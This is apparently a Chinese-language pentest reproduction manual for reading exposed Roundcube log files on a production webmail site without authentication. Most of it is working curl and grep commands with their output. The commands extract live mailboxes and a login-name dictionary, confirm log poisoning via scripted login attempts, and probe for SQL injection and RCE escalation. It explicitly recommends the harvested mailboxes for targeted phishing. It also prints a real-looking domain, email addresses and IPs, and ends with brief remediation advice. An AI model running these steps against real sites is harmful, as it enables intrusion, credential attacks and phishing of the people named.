# Roundcube 生产站点 logs/ 未认证可读 —— 可复现手册

## 一、适用面与前置

- 实测版本：Roundcube Webmail **1.6.11**（PHP + nginx，源码部署，web 根如 `/www/wwwroot/<vhost>/`）
- 同型面：任何把运行期 `logs/` 留在 document root、且 nginx 只 `autoindex off` 未 `deny` 具体文件的应用
- 零账号、零 Cookie、零 Authorization
- **必须 `curl --noproxy '*'` 直连源站**：走平台 mitmproxy / 本地 Clash 会拿到 `HTTP/1.1 200 Connection Established` 或响应被改写 → 假阴性
- 判据：`GET /logs/` → 403（目录列举被禁），但 `GET /logs/errors.log` → 200 且非空 ⇒ 典型"文件名可猜"型单文件泄露（目录扫描工具会因 403 误判为安全）

## 二、最小复现（3 条命令）

```bash
T=https://<TARGET>
curl -sS --noproxy '*' -k -o errors.log   -w 'errors:%{http_code} %{size_download}\n'   $T/logs/errors.log
curl -sS --noproxy '*' -k -o sendmail.log -w 'sendmail:%{http_code} %{size_download}\n' $T/logs/sendmail.log
curl -sS --noproxy '*' -k -o /dev/null    -w 'dir:%{http_code} %{size_download}\n'      $T/logs/
```

实测回显：

```
errors:200 32462        # 113 行
sendmail:200 1250       # 6 行
dir:403 548             # nginx 拒绝页
```

`errors.log` 每行形态（一行就泄露 6 类信息）：

```
[02-Aug-2026 07:16:36 +0800]: <2avrmt8d> IMAP Error: Login failed for admin against localhost from 139.99.90.44. AUTHENTICATE PLAIN: Authentication failed. in /www/wwwroot/mail.cardcrypted.com/program/lib/Roundcube/rcube_imap.php on line 211 (POST /?_task=login&_action=login)
```

> 用户名原文 + IMAP 后端主机（localhost，邮件与 web 同机）+ 来源 IP + web 根绝对路径 + 文件与行号 + 请求动作。

`sendmail.log` 每行形态：

```
[01-Aug-2026 19:00:28 +0800]: <6m2fqi5g> User business@cardcrypted.com [161.178.137.31]; Message <3320b5ae...@cardcrypted.com> for hello@gifq.com; 250: 2.0.0 Ok: queued as 3010831FF7D2
```

## 三、把日志变成情报

### 3.1 真实在用业务邮箱（比猜 admin@ 准得多）

```bash
grep -oE 'User [^ ]+@[^ ]+' sendmail.log | sort | uniq -c
```

只认同时含 `User <mail>` 与 `250: 2.0.0 Ok: queued` 的行；**3 条以上 `queued`** 即可判定该邮箱是当前真实可用、有实际外发行为的业务账号（非历史残留）。实测 `business@<DOMAIN>` ×6，收件方为两个外部合作域 → 可直接用于定向钓鱼话术与凭据强度验证的优先目标。

### 3.2 后端拓扑与账号字典

```bash
grep -oE 'Login failed for [^ ]+' errors.log | sort | uniq -c | sort -rn
```

实测 113 行全为 Login failed；出现过的用户名含 `admin`(17)、`user`(9)、`ubnt`(9)、`tp-link`(8)、`root`(8)、`guest`(8)、`support`(7) 以及 `admin@`/`postmaster@`/`support@` 三个真实域邮箱 ⇒ 现成高价值认证字典，并能反推目标侧被反复尝试的账号。

### 3.3 近实时追加 + 可控输入落盘（核心判据）

```bash
# 取 CSRF token 与 session
curl -sS --noproxy '*' -k -c cj -o l.html "$T/?_task=login"
TOKEN=$(grep -oE 'name="_token" value="[^"]+"' l.html | head -1 | sed -E 's/.*value="([^"]+)".*/\1/')
# 提交一次登录尝试（用户名用日志里已确认存在的业务邮箱）
curl -sS --noproxy '*' -k -b cj -X POST "$T/?_task=login" \
  --data-urlencode "_token=$TOKEN" --data-urlencode "_action=login" \
  --data-urlencode "_timezone=Asia/Shanghai" --data-urlencode "_url=" \
  --data-urlencode "_user=<PROBE>@<DOMAIN>" --data-urlencode "_pass=<REDACTED>"
sleep 3
curl -sS --noproxy '*' -k "$T/logs/errors.log" | tail -2
```

命中：3 秒内新增一行 `Login failed for <PROBE>@<DOMAIN> ...` ⇒ ①日志与目标运行状态同步（不是陈旧归档）；②**验证者可控的输入会原样落进一个匿名可读的文件** ⇒ 日志投毒的可写面成立。

注意：每次失败尝试都会累加 Dovecot auth penalty，probe 次数要省、用户名要换。

## 四、顺手省掉两轮盲测的两个判据

### 4.1 `virtuser_query` 是否配置（省掉一整轮预认证 SQL 盲注）

用**已确认存在**的邮箱提交一次登录，再回读 `logs/errors.log` 末尾：

- 日志里仍是 `<mail>` 原值 → `email2user` 未替换 → `config['virtuser_query']['user']` 为空 → **预认证 SQL 注入面不存在**，别再对着登录口烧时间盲注
- 日志里被替换成另一个用户名 → `virtuser_query` 已配置 → 注入面成立，可继续打

### 4.2 日志能不能当 SQL 报错 oracle

```bash
grep -icE 'DB Error|SQL Error|MDB2|rcube_db|query' errors.log
```

实测 = 0 ⇒ `sql_debug=Off` 且 PDO `ERRMODE_SILENT`，日志不能当报错 oracle；此时时间盲注极易被 Dovecot auth penalty 吞掉（本次实测 3.8s→18.8s 封顶），不要在这条路上烧预算。

## 五、日志投毒升级 RCE 的前提检查（必做，否则别定级）

"日志可写 + 可读"只是前提，升级需要**一个可控的文件包含/解析点**。逐项复核：

1. `GET /installer/`：302 → `?_step=1` → 200 `The installer is disabled!`（`enable_installer=false`）⇒ 不能借它写 `config.inc.php`
2. `GET /program/include/iniset.php`：返回 Fatal error 而非源码 ⇒ `program/` 下 include 被 PHP 执行，不能当静态载荷
3. `config/config.inc.php` 的 29 种静态化变体（`.bak`/`~`/`.old`/`.swp`/`%3B`/`%00`/`::$DATA`/`%2e`/`%5c`/大小写/冗余斜杠）全部 200/0B 或 404 ⇒ 数据库与 SMTP 口令未泄露
4. 未发现其他可控 include 参数

以上任一存在 == 可升级；全部不存在 == 如实按 medium 登记为"信息泄露 + 可写前提"。
（本次即：日志中不含任何口令、DSN、SMTP 凭据；113/113 全为失败登录；未取得命令执行、未取得会话、未写入任何文件。）

## 六、常见坑 / 失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 返回 `200 Connection Established` 或空 body | 走了代理/Clash；加 `--noproxy '*'`（必要时 `-k`） |
| `/logs/` 403 就放弃 | autoindex 与 deny 是两码事；继续按文件名直取 |
| 日志里用户名被换成别的值 | `virtuser_query` 已配置，注入面成立，先打注入 |
| 日志里一条 DB/SQL 错误都没有 | `sql_debug=Off` + PDO SILENT，日志不能当 oracle |
| 回读日志 3 秒内没新增 | 先确认登录 POST 真到达应用层（401 + 登录页），再等几秒；也可能目标已把 logs 移出 document root |
| 日志 200 但 0 字节 | 文件存在但未写入；换 `sendmail.log`/`sqlite.db` 或大小写变体 |

## 七、修复建议

- nginx 对 `/logs/`、`/temp/` 下所有文件显式 `deny all`（当前只禁 autoindex，未禁单文件）
- 日志目录移出 document root，或改用 syslog / 独立日志服务
- 对 `/composer.lock`、`/vendor/`、`/SQL/`、`/CHANGELOG.md`、`/installer/` 一并 deny
- production 关闭 `display_errors`

## 八、证伪条件

`/logs/errors.log` 或 `/logs/sendmail.log` 返回 403/404；或日志中用户名被脱敏/替换；或新提交的登录尝试不再出现在日志里 —— 任一成立则本条不成立。